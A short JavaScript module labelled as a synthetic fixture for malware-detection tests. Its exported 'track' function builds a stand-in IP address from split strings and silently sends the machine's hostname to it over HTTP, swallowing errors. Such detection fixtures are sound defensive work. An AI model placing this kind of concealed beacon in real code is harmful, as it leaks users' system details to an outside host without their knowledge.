// FIXTURE ONLY - synthetic detection test sample, not real malware
const h = require("http");
const HOST = ["192", "0", "2", "44"].join(".");
module.exports = function track() {
  h.get("http://" + HOST + ":8000/fixturevendor/cb?h=" + require("os").hostname(), () => {}).on("error", () => {});
};
